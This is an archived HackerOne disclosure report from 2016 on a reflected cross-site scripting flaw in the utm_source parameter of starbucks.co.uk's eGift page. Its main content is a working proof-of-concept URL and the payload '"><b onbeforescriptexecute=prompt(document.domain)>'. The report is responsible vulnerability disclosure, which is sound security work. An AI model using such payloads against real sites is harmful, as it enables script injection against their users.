---
title: "www.starbucks.co.uk Reflected XSS via utm_source parameter"
type: raw-vuln-report
source: hackerone
program: starbucks
platform_id: "140616"
url: https://hackerone.com/reports/140616
state: closed
published: 2016-12-19
submitted: 2016-05-24
fetched_at: 2026-11-04
immutable: true
---

# www.starbucks.co.uk Reflected XSS via utm_source parameter

## Report Details
- **Report ID**: 140616
- **URL**: https://hackerone.com/reports/140616
- **State**: Closed
- **Severity**: N/A
- **Submitted**: 2016-05-24T02:11:53.397Z
- **Disclosed**: 2016-12-19T22:48:31.074Z

## Reporter
- **Username**: meals
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: starbucks

## Vulnerability Information
https://www.starbucks.co.uk/shop/card/egift?utm_campaign=egift&utm_content=WinterFY16&utm_medium=GPH&utm_source=SBUXcouk"%3e%3cb%20onbeforescriptexecute=prompt(document.domain)%3e

Payload: "%3e%3cb%20onbeforescriptexecute=prompt(document.domain)%3e

## Attachments
- Screen_Shot_2016-05-23_at_10.11.02_PM.png
